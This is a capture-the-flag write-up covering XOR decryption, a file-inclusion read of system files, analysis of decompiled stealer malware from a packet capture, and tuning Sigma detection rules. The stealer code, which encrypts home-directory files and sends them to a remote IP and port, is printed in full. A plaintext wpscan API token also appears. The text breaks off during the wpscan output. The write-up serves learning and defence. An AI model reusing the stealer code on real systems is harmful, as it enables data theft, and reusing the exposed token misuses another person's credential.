# Overflow The Jackpot CTF
![1](1.png)

# Challange 1
![2](2.png)

This is same how ctf start with, first flag as somewhere in front.
and flag is

```
THM{I_R3@d_Th3_Rul3s_aNd_ACKnowledge_Th3M}
```
---
# Challange 2 - B1t Recovery
![3](3.png)
![4](4.png)

First download and extract challange files, and we got 2 files, `challange.py` and `encrypted.bin`.
## encrypted.bin
```
9f86833893febc1c80fdb71cb9fdad73bdabbc1a9486fa309480fd35ae9c9101f8fda01c9fa6ff10948b8e30b2b3
```
![5](5.png)

## challange.py
```sh
import os
from pwn import *

key = os.urandom(4)
flag = b"THM{FAKE_FLAG_FOR_TESTING}" # fake flag, look at encrypted.bin and figure out the vulnerability in this encryption method.

encrypted = xor(flag, key)

with open("encrypted.bin", "wb") as f:
	f.write(encrypted)
```

I added print lines, so i can get `key and hex encrypted data`.
and got in first run
```
python challenge.py 
Key: 7cef4054
Encrypted: 28a70d2f3aae0b1123a90c153bb0061b2eb014112fbb091a3b92
Length: 26
```

This ciphertext in hex:
```
28 a7 0d 2f 3a ae 0b 11 23 a9 0c 15 3b b0 06 1b 2e b0 14 11 2f bb 09 1a 3b 92
```
with key:
```
7c ef 40 54
```
For the plaintext starting with: `THM{`

Here, the XOR is:
```
T  = 54
H  = 48
M  = 4d
{  = 7b
```
So:
```
54 ^ 7c = 28
48 ^ ef = a7
4d ^ 40 = 0d
7b ^ 54 = 2f
```
So we now we have values for comparisons.

The challange ciphertext:
```
9f 86 83 38 93 fe bc 1c 80 fd b7 1c b9 fd ad 73 bd ab bc 1a 94 86 fa 30 94 80 fd 35 ae 9c 91 01 f8 fd a0 1c 9f a6 ff 10 94 8b 8e 30 b2 b3
```
If that ciphertext also represents a plaintext beginning with `THM{`, its first four key bytes would be:
```
9f ^ 54 = cb
86 ^ 48 = ce
83 ^ 4d = ce
38 ^ 7b = 43
```
So its key would begin:
```
cb ce ce 43
```

Now we have our key.
And next,
```sh
key1 = bytes.fromhex("cbcece43")

with open("encrypted.bin", "rb") as f:
    encrypted1 = f.read()

decrypted = xor(encrypted1, key1)

print(decrypted.decode(errors="replace"))
```

And now we got our flag😁️.
```
THM{X0r_K3y_Th1S_E@sy}
```
---
# challange 2 - Lost Fortune Included
![11](11.png)
![12](12.png)

## solution
### nmap
```sh
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 8b:8f:de:92:05:d2:92:26:a7:8a:a7:d3:46:67:dc:76 (ECDSA)
|_  256 e6:ba:15:b8:cc:79:7c:71:6c:72:de:63:fb:25:26:0f (ED25519)
80/tcp open  http    Apache httpd 2.4.58 ((Ubuntu))
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache/2.4.58 (Ubuntu)
|_http-title: VILLAGE ARCHIVE TERMINAL v2.3
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

### port 80
![13](13.png)

This look like `lfi` or `rfi`.
```
Request format: ?doc=<filename>
Only .pdf and .png documents are served from this terminal.
```

and finally found request smuugle,
![14](14.png)

but this didnt work. So again check lfi with:  https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/File%20Inclusion/Wrappers.md
and got value,
![15](15.png)

```sh
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
systemd-timesync:x:102:104:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:106::/nonexistent:/usr/sbin/nologin
syslog:x:104:110::/home/syslog:/usr/sbin/nologin
_apt:x:105:65534::/nonexistent:/usr/sbin/nologin
tss:x:106:111:TPM software stack,,,:/var/lib/tpm:/bin/false
uuidd:x:107:112::/run/uuidd:/usr/sbin/nologin
tcpdump:x:108:113::/nonexistent:/usr/sbin/nologin
sshd:x:109:65534::/run/sshd:/usr/sbin/nologin
landscape:x:110:115::/var/lib/landscape:/usr/sbin/nologin
pollinate:x:111:1::/var/cache/pollinate:/bin/false
ec2-instance-connect:x:112:65534::/nonexistent:/usr/sbin/nologin
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
lxd:x:998:100::/var/snap/lxd/common/lxd:/bin/false
fwupd-refresh:x:113:119:fwupd-refresh user,,,:/run/systemd:/usr/sbin/nologin
dhcpcd:x:114:65534:DHCP Client Daemon,,,:/usr/lib/dhcpcd:/bin/false
polkitd:x:997:997:User for polkitd:/:/usr/sbin/nologin
```
Next,
```
<VirtualHost *:80>
	# The ServerName directive sets the request scheme, hostname and port that
	# the server uses to identify itself. This is used when creating
	# redirection URLs. In the context of virtual hosts, the ServerName
	# specifies what hostname must appear in the request's Host: header to
	# match this virtual host. For the default virtual host (this file) this
	# value is not decisive as it is used as a last resort host regardless.
	# However, you must set it for any further virtual host explicitly.
	#ServerName www.example.com

	ServerAdmin webmaster@localhost
	DocumentRoot /var/www/html

	# Available loglevels: trace8, ..., trace1, debug, info, notice, warn,
	# error, crit, alert, emerg.
	# It is also possible to configure the loglevel for particular
	# modules, e.g.
	#LogLevel info ssl:warn

	ErrorLog ${APACHE_LOG_DIR}/error.log
	CustomLog ${APACHE_LOG_DIR}/access.log combined

	# For most configuration files from conf-available/, which are
	# enabled or disabled at a global level, it is possible to
	# include a line for only one particular virtual host. For example the
	# following line enables the CGI configuration for this host only
	# after it has been globally disabled with "a2disconf".
	#Include conf-available/serve-cgi-bin.conf
</VirtualHost>
```
and we got flag, after many search.
![16](16.png)



---
# challange 3 - Casino Heist
![6](6.png)
![7](7.png)

Download and extract and got a pcapng file - `stolen_jackpot.pcapng`.
Next, let's check it with wireshark.

And found there are only 4 files, other 3 are 404 status page, while last one is elf file.
![8](8.png)

And extracted it. Then do strings and find may python files name and things.
So,
```
$7z x stealer

7-Zip 25.01 (x64) : Copyright (c) 1999-2025 Igor Pavlov : 2025-08-03
 64-bit locale=en_IN Threads:128 OPEN_MAX:1024, ASM

Scanning the drive for archives:
1 file, 20559968 bytes (20 MiB)

Extracting archive: stealer
--
Path = stealer
Type = ELF
Physical Size = 20559968
CPU = AMD64
64-bit = +
Host OS = None
Characteristics = Executable file
Comment = 
{
STACK: Write Read
Segments: 9
Sections: 29
}
Headers Size = 2424

Everything is Ok

Files: 29
Size:       20553946
Compressed: 20559968
```

### radare2
![9](9.png)

and then decide to search for values,
![10](10.png)

using `pyinstxtractor-ng` extrac python pyc files, then pyc to py and found this:
```sh
## stealer.py
# Source Generated with Decompyle++
# File: stealer.pyc (Python 3.10)

import os
import socket
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
KEY = b'J4ckp0tH4ck3rKey'
IV = b'Iv_For_Exf1ltr8!'
HOST = '172.20.0.3'
PORT = 4444

def run():
    if socket.gethostname() != 'b0x':
        raise SystemExit
    for root, _, files in os.walk('/home'):
        for f in files:
            if f.endswith('.jackpot'):
                data = open(os.path.join(root, f), 'rb').read()
                enc = AES.new(KEY, AES.MODE_CBC, IV).encrypt(pad(data, 16))
                s = socket.socket()
                s.connect((HOST, PORT))
                s.sendall(f.encode() + b'\n' + enc)
                s.close()

run()
```

This gives encryption keys data, and port and ip which that was end too.
Let's check pcap file again.
![17](17.png)

and find encrypted flag:
![18](18.png)

```
9b cc 34 1f 83 74 f7 d0 31 a5 a0 ee 46 63 50 13 13 b1 54 66 b1 84 e3 3a 3f 29 5e fd 0c d1 b4 f5 c6 4b 48 dd 83 1b bc a7 ec 44 23 e3 78 2f 8f e5
```

next,
```sh
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

KEY = b'J4ckp0tH4ck3rKey'
IV  = b'Iv_For_Exf1ltr8!'

raw = bytes.fromhex("666c61672e6a61636b706f740a9bcc341f8374f7d031a5a0ee4663501313b"
                     "15466b184e33a3f295efd0cd1b4f5c64b48dd831bbca7ec4423e3782f8fe5")
nl = raw.index(b'\n')
fname, enc = raw[:nl].decode(), raw[nl+1:]

cipher = AES.new(KEY, AES.MODE_CBC, IV)
print(unpad(cipher.decrypt(enc), 16))
```

and we got our flag.

---

# Bonus challange - Fresh Powder
![19](19.png)
![20](20.png)

## solution - flag1
![21](21.png)
![22](22.png)

First with PR run checks.
![24](24.png)

Which failed so  need to check for problems and resolve it.
![23](23.png)

Problem was 
![25](25.png)

Problem was a number was expressed as string.
so code was
```sh
title: External RDP Logon From an Untrusted Source Grants Administrative Access
id: fc14f8ac-c4d3-4071-b717-c2b85dc463d2
status: experimental
description: Detects an interactive RDP logon carrying local administrator rights, arriving from a source outside Cascadia's known internal, VPN, and vendor network ranges, on any host in the estate, consistent with POWDER WOLF's initial access tradecraft.
author: morgan-reyes
logsource:
  product: windows
  service: security

detection:
  selection:
    EventID: 4624
    LogonType: '10'
  filter_known_range:
    IpAddress|startswith: '203.0.113.'
  condition: selection and not filter_known_range
```

Problem is `LogonType` value which need to be number, instead string was given.
With this `sigma rule check` pass, but environment verification failed.
![26](26.png)


Next change `IpAddress|startswith` to `IpAddress|startswith: '10.40.'`, keep improving and correcting data with `environment_routines.md`:
![27](27.png)
```
title: External RDP Logon From an Untrusted Source Grants Administrative Access
id: fc14f8ac-c4d3-4071-b717-c2b85dc463d2
status: experimental
description: Detects an interactive RDP logon carrying local administrator rights, arriving from a source outside Cascadia's known internal, VPN, and vendor network ranges, on any host in the estate, consistent with POWDER WOLF's initial access tradecraft.
author: morgan-reyes
logsource:
  product: windows
  service: security

detection:
  selection:
    EventID: 4624
    LogonType: 10
  filter_known_range:
    IpAddress|startswith: '10.40.'
  filter_known_range1:
    IpAddress|startswith: '10.90.'
    AccountName:
      - 'r.doyle'
      - 'k.nakamura'
      - 'p.okonkwo'
  filter_known_range2:
    IpAddress|startswith : '198.51.100.'
    AccountName: 'svc_summitdesk_support'
  filter_known_range3:
    AuthenticationPackageName: 'Anydesk'
    WorkstationName|startswith: 
      - 'SNW-PC'
      - 'ALD-PC'
      - 'TBL-PC'  
  condition: selection and not filter_known_range and not filter_known_range1 and not filter_known_range2 and not filter_known_range3

```
![28](28.png)

and problem was 
```
Bypass Attempt 1: Failed — Your rule missed an RDP session resumed via an Unlock logon from the same untrusted external source, your detection only recognizes a fresh interactive logon, not a reconnect to an existing disconnected session.
```
So here what i miss is same event id `4624` also keep record all logins, and this is `login type 7`.

```
title: External RDP Logon From an Untrusted Source Grants Administrative Access
id: fc14f8ac-c4d3-4071-b717-c2b85dc463d2
status: experimental
description: Detects an interactive RDP logon carrying local administrator rights, arriving from a source outside Cascadia's known internal, VPN, and vendor network ranges, on any host in the estate, consistent with POWDER WOLF's initial access tradecraft.
author: morgan-reyes
logsource:
  product: windows
  service: security

detection:
  selection:
    EventID: 4624
    LogonType: 
      - 10
      - 7 
  filter_known_range:
    IpAddress|startswith: '10.40.'
  filter_known_range1:
    IpAddress|startswith: '10.90.'
    AccountName:
      - 'r.doyle'
      - 'k.nakamura'
      - 'p.okonkwo'
  filter_known_range2:
    IpAddress|startswith : '198.51.100.'
    AccountName: 'svc_summitdesk_support'
  filter_known_range3:
    AuthenticationPackageName: 'Anydesk'
    WorkstationName|startswith: 
      - 'SNW-PC'
      - 'ALD-PC'
      - 'TBL-PC'  
  condition: selection and not filter_known_range and not filter_known_range1 and not filter_known_range2 and not filter_known_range3
```
and 
![29](29.png)

And then approve it and and merge it and got our first flag.

## solution - flag2
![30](30.png)
![31](31.png)

```
title: NetScan Enumerates Writable Administrative Shares via a Delete.me Access Test
id: 9ab1b326-e9e3-4b6b-b4c2-81857d774b0b
status: experimental
description: Detects file share object access checks referencing a delete.me marker file, consistent with a network scanning tool testing write access across every discovered administrative share, part of POWDER WOLF's discovery phase following initial access.
author: morgan-reyes
logsource:
  product: windows
  service: security

detection:
  selection:
    EventID: 5145
    ShareName|endswith: '$'
    RelativeTargetName: 'delete.me'
  filter_known_range:
    Access Mask: '0x130196'
  
  condition: selection and not filter_known_range
```
this just failed one test:
![32](32.png)

what left was just a `endswith` in this line `    RelativeTargetName: 'delete.me'`, so it will be `RelativeTargetName|endswith: 'delete.me'`.
```
title: NetScan Enumerates Writable Administrative Shares via a Delete.me Access Test
id: 9ab1b326-e9e3-4b6b-b4c2-81857d774b0b
status: experimental
description: Detects file share object access checks referencing a delete.me marker file, consistent with a network scanning tool testing write access across every discovered administrative share, part of POWDER WOLF's discovery phase following initial access.
author: morgan-reyes
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 5145
    ShareName|endswith: '$'
    RelativeTargetName|endswith: 'delete.me'
  filter_known_range:
    Access Mask: '0x130196'
  
  condition: selection and not filter_known_range
```

and got our flag.
![33](33.png)

## solution - flag3
![34](34.png)
![35](35.png)

and update too,
```
title: Remote Access Tool Installed as a Service on Server Infrastructure
id: 6e4f2418-b99a-4df2-868f-fe4086055996
status: experimental
description: Detects a remote access application installed as a Windows service on server tier infrastructure, where Cascadia's own helpdesk only ever deploys these tools on end user workstations, consistent with POWDER WOLF's persistence tradecraft on the domain controller.
author: morgan-reyes
logsource:
  product: windows
  service: system
detection:
  selection:
    EventID: 7045
    ServiceName: 'AnyDesk'
    ServiceFileName|contains: 'AnyDesk.exe'
  filter_known_range:
    ComputerName|startswith: 
      - 'SNW-PC'
      - 'ALD-PC'
      - 'TBL-PC' 
  condition: selection and not filter_known_range
```
![36](36.png)
Failed 3 test, so 
```
Bypass Attempt 1: Failed — Your rule missed ScreenConnect installed as a service on a domain controller, your detection only recognizes AnyDesk, not the broader family of remote access tools that could achieve the same persistence.
Bypass Attempt 2: Failed — Your rule missed TeamViewer installed as a service on a domain controller, your detection only recognizes AnyDesk, not the broader family of remote access tools that could achieve the same persistence.
Bypass Attempt 3: Failed — Your rule missed an AnyDesk install that used a disguised, innocuous sounding service name, a filter or selection anchored only to the service's display name instead of the actual binary path it runs misses this, the name is trivial to customize at install time, the real executable path is not.
Bypass Attempt 4: Passed
```

New rules is:
```
title: Remote Access Tool Installed as a Service on Server Infrastructure
id: 6e4f2418-b99a-4df2-868f-fe4086055996
status: experimental
description: Detects a remote access application installed as a Windows service on server tier infrastructure, where Cascadia's own helpdesk only ever deploys these tools on end user workstations, consistent with POWDER WOLF's persistence tradecraft on the domain controller.
author: morgan-reyes
logsource:
  product: windows
  service: system

detection:
  selection:
    ServiceFileName|contains:
      - 'AnyDesk.exe'
      - 'ScreenConnect'
      - 'TeamViewer'
  filter_known_range:
    ComputerName|startswith: 
      - 'SNW-PC'
      - 'ALD-PC'
      - 'TBL-PC' 
  condition: selection and not filter_known_range
```

and got flag this passwrd all other 3 test.


## solution - flag4
![37](37.png)
![38](38.png)

And start with initial rule update was:

```
title: 7-Zip Archives Data Directly From a Live Network Share
id: 2a3f3da0-0725-4ef1-a857-05fcf21b0f8c
status: experimental
description: Detects a 7-Zip archiving operation whose command line references a UNC network share path directly rather than local user documents, consistent with POWDER WOLF's collection staging ahead of exfiltration.
author: morgan-reyes
logsource:
  product: windows
  category: process_creation

detection:
  selection:
    Image|endswith:
      - '\7zG.exe'
      - '\7zFM.exe'
      - '\7z.exe'
  filter_type:
    ParentCommandLine|endswith: '\MonthlyArchive.vbs'
    ParentImage|endswith: 'wscript.exe'
  filter_type1:
    CommandLine|contains: 'ReservationsExport'
  condition: selection and not (filter_type and filter_type1)
```

and after many test
```
detection:
  selection:
    Image|endswith:
      - '\7zG.exe'
      - '\7zFM.exe'
      - '\7z.exe'
    CommandLine|contains:
      - 'FS-RESV01\'
      - 'BKP-CSRC01\'
      - 'DC-CSRC01\'
      - 'DC-CSRC02\'
      - 'DC-CSRC03\'
      - 'HV-CSRC01\'

  filter_monthly_export:
    ParentImage|endswith: '\wscript.exe'
    ParentCommandLine|contains: 'MonthlyArchive.vbs'
    CommandLine|contains: 'ReservationsExport_'

  condition: selection and not filter_monthly_export
```

This failed when final auto test because of 3 conditions.
```
Bypass Attempt 1: Failed  — Your rule missed WinRAR archiving directly from a network share, your  detection only recognizes 7-Zip, not the broader family of archiving  tools that could achieve the same collection.

Bypass Attempt 2: Failed  — Your rule missed PowerShell's own Compress-Archive cmdlet archiving  directly from a network share, your detection only recognizes third  party archiving tools, not this built in method that needs no extra  binary at all.

Bypass Attempt 3: Failed  — Your rule missed a copy of 7-Zip's own binary running under a  different, innocuous filename, a rule anchored on the process image name  alone instead of the file's actual original file name metadata misses  this, the filename is trivial to change, the embedded metadata is not.

Bypass Attempt 4: Passed

Bypass Attempt 5: Passed
```
so final corrected code is.

```
title: 7-Zip Archives Data Directly From a Live Network Share
id: 2a3f3da0-0725-4ef1-a857-05fcf21b0f8c
status: experimental
description: Detects a 7-Zip archiving operation whose command line references a UNC network share path directly rather than local user documents, consistent with POWDER WOLF's collection staging ahead of exfiltration.
author: morgan-reyes
logsource:
  product: windows
  category: process_creation

detection:
  selection_archiver_tools:
    OriginalFileName:
      - '7z.exe'
      - '7zFM.exe'
      - '7zG.exe'
      - 'WinRAR.exe'
      - 'Rar.exe'
    CommandLine|contains:
      - 'FS-RESV01\'
      - 'BKP-CSRC01\'
      - 'DC-CSRC01\'
      - 'DC-CSRC02\'
      - 'DC-CSRC03\'
      - 'HV-CSRC01\'

  selection_ps_tool:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
    CommandLine|contains:
      - 'Compress-Archive'

  selection_ps_share:
    CommandLine|contains:
      - 'FS-RESV01\'
      - 'BKP-CSRC01\'
      - 'DC-CSRC01\'
      - 'DC-CSRC02\'
      - 'DC-CSRC03\'
      - 'HV-CSRC01\'

  filter_monthly_export:
    ParentImage|endswith:
      - '\wscript.exe'
    ParentCommandLine|contains:
      - 'MonthlyArchive.vbs'
    CommandLine|contains:
      - 'ReservationsExport_'

  condition: (selection_archiver_tools or (selection_ps_tool and selection_ps_share)) and not filter_monthly_export
```

And we got flag.


## solution - flag5
![39](39.png)
![40](40.png)

And start with initial rule update was:
```
title: Lynx Ransomware Payload Executed With Distinctive Encryption Flags
id: fef37376-5b9b-4ada-b67b-2ce4d9177323
status: experimental
description: Detects execution of the Lynx ransomware payload via its distinctive command line flags controlling target drive, encryption speed, and verbosity, consistent with POWDER WOLF's fleet wide deployment staging.
author: morgan-reyes
logsource:
  product: windows
  category: process_creation

detection:
  selection:
    ParentImage|endswith: '\services.exe'
    CommandLine|contains: 'w.exe'
  condition: selection
```
This `w.exe` has 4 alerts.
![41](41.png)

then first change
```
title: Lynx Ransomware Payload Executed With Distinctive Encryption Flags
id: fef37376-5b9b-4ada-b67b-2ce4d9177323
status: experimental
description: Detects execution of the Lynx ransomware payload via its distinctive command line flags controlling target drive, encryption speed, and verbosity, consistent with POWDER WOLF's fleet wide deployment staging.
author: morgan-reyes
logsource:
  product: windows
  category: process_creation

detection:
  selection:
    ParentImage|endswith: '\cmd.exe'
    CommandLine|contains: 'w.exe'
  condition: selection
```

This passed validation but failed in automated red team test,
```
Bypass Attempt 1: Failed — Your rule missed the payload invoked through PowerShell instead of a plain command prompt, if your detection depends on a specific parent shell it does not generalize past the one shown in the sample data.
Bypass Attempt 2: Failed — Your rule missed the payload launched directly with no command shell involved at all, its distinctive flag combination is the real signal, not what launched it.
Bypass Attempt 3: Failed — Your rule missed a payload renamed and relocated to the exact install path of the legitimate disk maintenance tool, a filter anchored only to that path instead of also requiring the tool's own original file name metadata wrongly exempts this, the path alone is something an attacker who has already mapped the environment could reproduce.
Bypass Attempt 4: Passed
```

So next iteration,
```
title: Lynx Ransomware Payload Executed With Distinctive Encryption Flags
id: fef37376-5b9b-4ada-b67b-2ce4d9177323
status: experimental
description: Detects execution of the Lynx ransomware payload via its distinctive command line flags controlling target drive, encryption speed, and verbosity, consistent with POWDER WOLF's fleet wide deployment staging.
author: morgan-reyes
logsource:
  product: windows
  category: process_creation

detection:
  selection:
    ParentImage|endswith: 
      - '\cmd.exe'
      - '\powershell.exe'
    CommandLine|contains: 
      - 'w.exe'
      - '--dir' 
      - '--mode fast'
  filter_diskoptimizer:
    OriginalFileName: 'DiskOptimizer.exe'
  condition: selection and not filter_diskoptimizer
```

This passed 3/4 automated red team test,
```
Bypass Attempt 1: Passed
Bypass Attempt 2: Failed — Your rule missed the payload launched directly with no command shell involved at all, its distinctive flag combination is the real signal, not what launched it.
Bypass Attempt 3: Passed
Bypass Attempt 4: Passed
```

This bypass2 it saying that with no shell involved, so only distictive flag combination means, `--dir` and `--mode fast` is what really let all type of this application executaion can be found. so,
```
title: Lynx Ransomware Payload Executed With Distinctive Encryption Flags
id: fef37376-5b9b-4ada-b67b-2ce4d9177323
status: experimental
description: Detects execution of the Lynx ransomware payload via its distinctive command line flags controlling target drive, encryption speed, and verbosity, consistent with POWDER WOLF's fleet wide deployment staging.
author: morgan-reyes
logsource:
  product: windows
  category: process_creation

detection:
  selection:
    CommandLine|contains: 
      - '--dir' 
      - '--mode fast'
  filter_diskoptimizer:
    OriginalFileName: 'DiskOptimizer.exe'
  condition: selection and not filter_diskoptimizer
```

![43](43.png)

And we got our flag.
---

# challange4 - Agent P
![44](44.png)
![45](45.png)

Start with nmap
## nmap
```
 $nmap -p- -A -v 10.48.131.39
Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-24 12:39 IST
Host is up (0.036s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 6d:56:77:74:fe:58:2a:2b:c1:b2:2f:5e:dd:94:18:34 (ECDSA)
|_  256 71:f7:5c:5b:47:b5:06:79:c2:14:a4:f0:32:ef:30:80 (ED25519)
80/tcp open  http    Apache httpd 2.4.58 ((Ubuntu))
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: An incorporation of sorts!
|_http-generator: WordPress 6.9
|_http-server-header: Apache/2.4.58 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

NSE: Script Post-scanning.
Initiating NSE at 12:40
Completed NSE at 12:40, 0.00s elapsed
Initiating NSE at 12:40
Completed NSE at 12:40, 0.00s elapsed
Initiating NSE at 12:40
Completed NSE at 12:40, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 41.84 seconds
```

## wpscan
```
$wpscan --url http://10.48.131.39/ --api-token gLLSEChhKGPxPpm5f7Fq2zyZphtFUjmuEB4OZEx5DVs
_______________________________________________________________
         __          _______   _____
         \ \        / /  __ \ / ____|
          \ \  /\  / /| |__) | (___   ___  __ _ _ __ ®
           \ \/  \/ / |  ___/ \___ \ / __|/ _` | '_ \
            \  /\  /  | |     ____) | (__| (_| | | | |
             \/  \/   |_|    |_____/ \___|\__,_|_| |_|

         WordPress Security Scanner by the WPScan Team
                         Version 3.8.28
       Sponsored by Automattic - https://automattic.com/
       @_WPScan_, @ethicalhack3r, @erwan_lr, @firefart
_______________________________________________________________

[+] URL: http://10.48.131.39/ [10.48.131.39]
[+] Started: Mon Aug 24 13:05:58 2026

Interesting Finding(s):

[+] Headers
 | Interesting Entry: Server: Apache/2.4.58 (Ubuntu)
 | Found By: Headers (Passive Detection)
 | Confidence: 100%

[+] XML-RPC seems to be enabled: http://10.48.131.39/xmlrpc.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%
 | References:
 |  - http://codex.wordpress.org/XML-RPC_Pingback_API
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_ghost_scanner/
 |  - https://www.rapid7.com/db/modules/auxiliary/dos/http/wordpress_xmlrpc_dos/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_xmlrpc_login/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_pingback_access/

[+] WordPress readme found: http://10.48.131.39/readme.html
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] Upload directory has listing enabled: http://10.48.131.39/wp-content/uploads/
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] The external WP-Cron seems to be enabled: http://10.48.131.39/wp-cron.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 60%
 | References:
 |  - https://www.iplocation.net/defend-wordpress-from-ddos
 |  - https://github.com/wpscanteam/wpscan/issues/1299

[+] WordPress version 6.9 identified (Insecure, released on 2025-12-02).
 | Found By: Rss Generator (Passive Detection)
 |  - http://10.48.131.39/index.php/feed/, <generator>https://wordpress.org/?v=6.9</generator>
 |  - http://10.48.131.39/index.php/comments/feed/, <generator>https://wordpress.org/?v=6.9</generator>
 |
 | [!] 14 vulnerabilities identified:
 |
 | [!] Title: WP < 7.0.2 - Facilitated SQLi
 |     Fixed in: 6.9.5
 |     References:
 |      - https://wpscan.com/vulnerability/82a6c423-547b-4910-aea5-044070b08949
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2026-60137
 |      - https://wordpress.org/news/2026/07/wordpress-7-0-2-release/
 |      - https://github.com/WordPress/wordpress-develop/security/advisories/GHSA-fpp7-x2x2-2mjf
 |
 | [!] Title: WordPress < 7.0.2 - REST API batch-route confusion and SQLi to RCE
 |     Fixed in: 6.9.5
 |     References:
 |      - https://wpscan.com/vulnerability/73310d64-e790-4a78-ab0a-12995b762dba
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2026-63030
 |      - https://wordpress.org/news/2026/07/wordpress-7-0-2-release/
 |      - https://github.com/WordPress/wordpress-develop/security/advisories/GHSA-ff9f-jf42-662q
 |
 | [!] Title: WP < 7.0.3 - Subscriber+ Email Change Confirmation Bypass
 |     Fixed in: 6.9.6
 |     References:
 |      - https://wpscan.com/vulnerability/5ca38157-6fae-4271-a242-2a8584505d1e
 |      - https://wordpress.org/news/2026/08/wordpress-7-0-3-release/
 |
 | [!] Title: WP < 7.0.3 - Unauthenticated Blind SSRF
 |     Fixed in: 6.9.6
 |     References:
 |      - https://wpscan.com/vulnerability/e1b9918e-1db9-4d95-be44-3241e52946eb
 |      - https://wordpress.org/news/2026/08/wordpress-7-0-3-release/
 |
 | [!] Title: WP < 7.0.3 - Unauthenticated Internal Note Disclosure via Comment Feeds
 |     Fixed in: 6.9.6
 |     References:
 |      - https://wpscan.com/vulnerability/44de300f-c00a-4702-b215-2286b48495f7
 |      - https://wordpress.org/news/2026/08/wordpress-7-0-3-release/
 |
 | [!] Title: WP < 7.0.3 - Author+ CSS Injection
 |     Fixed in: 6.9.6
 |     References:
 |      - https://wpscan.com/vulnerability/1e4f9122-22b9-4fa2-913a-6e84d31ec14c
 |      - https://wordpress.org/news/2026/08/wordpress-7-0-3-release/
 |
 | [!] Title: WP < 7.0.3 - Unauthenticated Non-Public Post Type Slug Disclosure
 |     Fixed in: 6.9.6
 |     References:
 |      - https://wpscan.com/vulnerability/cc82dffb-16ea-4ae1-a513-e3ada8e574a0
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2023-5692
 |      - https://wordpress.org/news/2026/08/wordpress-7-0-3-release/
 |
 | [!] Title: WP < 7.0.3 - Contributor+ Stored XSS in Quick Edits
 |     Fixed in: 6.9.6
 |     References:
 |      - https://wpscan.com/vulnerability/72b68d3f-77a0-47dd-9624-e3631409a352
 |      - https://wordpress.org/news/2026/08/wordpress-7-0-3-release/
 |
 | [!] Title: WP < 7.0.3 - Subscriber+ Arbitrary Site Creation on Multisite
 |     Fixed in: 6.9.6
 |     References:
 |      - https://wpscan.com/vulnerability/b9b44801-3260-4f5a-a4cb-74f2de87e0d1
 |      - https://wordpress.org/news/2026/08/wordpress-7-0-3-release/
 |
 | [!] Title: WP < 7.0.3 - Contributor+ Stored XSS via Emoji Settings Element
 |     Fixed in: 6.9.6
 |     References:
 |      - https://wpscan.com/vulnerability/3d6b8acc-ea6e-4298-872a-15ac4310be68
 |      - https://wordpress.org/news/2026/08/wordpress-7-0-3-release/
 |
 | [!] Title: WP < 7.0.3 - Reflected XSS
 |     Fixed in: 6.9.6
 |     References:
 |      - https://wpscan.com/vulnerability/4594236f-c7ad-41d6-945b-170eaabe2b75
 |      - https://wordpress.org/news/2026/08/wordpress-7-0-3-release/
 |
 | [!] Title: WP < 7.0.3 - Contributor+ Stored XSS via Gutenberg Post Date Block
 |     Fixed in: 6.9.6
 |     References:
 |      - https://wpscan.com/vulnerability/ab27598f-1994-433b-9c3c-f3c436a788e8
 |      - https://wordpress.org/news/2026/08/wordpress-7-0-3-release/
 |
